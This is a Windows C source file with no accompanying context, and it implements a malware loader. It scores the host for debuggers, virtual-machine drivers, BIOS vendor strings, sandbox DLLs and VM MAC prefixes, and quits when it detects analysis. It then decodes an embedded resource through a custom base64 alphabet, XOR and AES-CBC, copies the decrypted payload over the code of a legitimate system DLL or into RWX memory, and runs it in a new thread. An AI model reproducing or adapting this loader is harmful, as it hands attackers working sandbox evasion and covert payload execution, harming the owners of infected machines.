#include <windows.h>
#include <bcrypt.h>
#include <iphlpapi.h>
#include <string.h>

typedef NTSTATUS (NTAPI *pNtProtectVirtualMemory)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
static const char B64[] = "QWERTYUIOPASDFGHJKLZXCVBNMqwertyuiopasdfghjklzxcvbnm1234567890+/";
static const BYTE XKEY[32] = {0x11,0x9e,0x04,0xb7,0x5c,0x28,0xf0,0x63,0x8a,0x3d,0xd9,0x72,0x06,0xc4,0x4f,0xa1,0x85,0x2b,0xe8,0x19,0x6f,0xd2,0x37,0x90,0x4c,0xb5,0x0e,0x7a,0xfc,0x51,0x23,0x68};

static int vm_score() {
    int score = 0;
    if (IsDebuggerPresent()) score += 4;
    SYSTEM_INFO si; GetSystemInfo(&si);
    if (si.dwNumberOfProcessors < 2) return 99;
    const char* drv[] = {"C:\\Windows\\System32\\drivers\\vmhgfs.sys",
        "C:\\Windows\\System32\\drivers\\VBoxGuest.sys",
        "C:\\Windows\\System32\\drivers\\vmmouse.sys"};
    for (int i = 0; i < 3; i++)
        if (GetFileAttributesA(drv[i]) != INVALID_FILE_ATTRIBUTES) score++;
    HKEY hk; char bios[256] = {}; DWORD sz = sizeof(bios);
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, "HARDWARE\\DESCRIPTION\\System\\BIOS", 0, KEY_READ, &hk) == ERROR_SUCCESS) {
        if (RegQueryValueExA(hk, "SystemManufacturer", 0, 0, (LPBYTE)bios, &sz) == ERROR_SUCCESS)
            if (strstr(bios, "VMware") || strstr(bios, "VirtualBox") || strstr(bios, "QEMU")) score++;
        RegCloseKey(hk);
    }
    if (GetModuleHandleA("SbieDll.dll")) score++;
    if (GetModuleHandleA("cuckoomon.dll")) score++;
    IP_ADAPTER_INFO ai[8]; ULONG len = sizeof(ai);
    if (GetAdaptersInfo(ai, &len) == ERROR_SUCCESS) {
        BYTE* m = ai[0].Address;
        if ((m[0]==0x00&&m[1]==0x05&&m[2]==0x69) || (m[0]==0x00&&m[1]==0x0C&&m[2]==0x29) ||
            (m[0]==0x08&&m[1]==0x00&&m[2]==0x27)) score++;
    }
    return score;
}

static int b64val(char c) { const char* p = strchr(B64, c); return p ? (int)(p - B64) : -1; }
static DWORD custom_b64_decode(const char* in, DWORD n, BYTE* out) {
    DWORD o = 0;
    for (DWORD i = 0; i + 3 < n; i += 4) {
        int a=b64val(in[i]), b=b64val(in[i+1]), c=b64val(in[i+2]), d=b64val(in[i+3]);
        if (a<0||b<0) break;
        out[o++] = (BYTE)((a<<2)|(b>>4));
        if (c>=0) out[o++] = (BYTE)(((b&15)<<4)|(c>>2));
        if (d>=0) out[o++] = (BYTE)(((c&3)<<6)|d);
    }
    return o;
}

static DWORD aes256_cbc_decrypt(BYTE* data, DWORD len, const BYTE* key, BYTE* iv) {
    BCRYPT_ALG_HANDLE alg; BCRYPT_KEY_HANDLE kh; DWORD out = 0, objlen = 0, cb = 0;
    BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, 0, 0);
    BCryptSetProperty(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    BCryptGetProperty(alg, BCRYPT_OBJECT_LENGTH, (PUCHAR)&objlen, 4, &cb, 0);
    BYTE* obj = (BYTE*)HeapAlloc(GetProcessHeap(), 0, objlen);
    BCryptGenerateSymmetricKey(alg, &kh, obj, objlen, (PUCHAR)key, 32, 0);
    BCryptDecrypt(kh, data, len, 0, iv, 16, data, len, &out, BCRYPT_BLOCK_PADDING);
    BCryptDestroyKey(kh); BCryptCloseAlgorithmProvider(alg, 0); HeapFree(GetProcessHeap(), 0, obj);
    return out;
}

int WINAPI WinMain(HINSTANCE h, HINSTANCE, LPSTR, int) {
    if (vm_score() > 3) return 0;
    HRSRC res = FindResourceA(0, MAKEINTRESOURCEA(100), RT_RCDATA);
    HGLOBAL g = LoadResource(0, res);
    DWORD rsz = SizeofResource(0, res);
    const char* enc = (const char*)LockResource(g);
    BYTE* stage = (BYTE*)VirtualAlloc(0, rsz, MEM_COMMIT, PAGE_READWRITE);
    DWORD n = custom_b64_decode(enc, rsz, stage);
    for (DWORD i = 0; i < n; i++) stage[i] ^= XKEY[i % 32];
    BYTE iv[16]; memcpy(iv, stage, 16);
    n = aes256_cbc_decrypt(stage + 16, n - 16, XKEY, iv);
    HMODULE legit = LoadLibraryA("apphelp.dll");
    if (!legit) legit = LoadLibraryA("propsys.dll");
    PVOID base = (PVOID)((BYTE*)legit + 0x1000);
    SIZE_T region = n;
    auto NtProtectVirtualMemory = (pNtProtectVirtualMemory)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtProtectVirtualMemory");
    ULONG old = 0;
    PVOID target = base;
    if (!legit || NtProtectVirtualMemory(GetCurrentProcess(), &target, &region, PAGE_EXECUTE_READWRITE, &old) != 0) {
        target = VirtualAlloc(0, n, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        base = target;
    }
    memcpy(base, stage + 16, n);
    CreateThread(0, 0, (LPTHREAD_START_ROUTINE)base, 0, 0, 0);
    Sleep(60000);
    return 0;
}
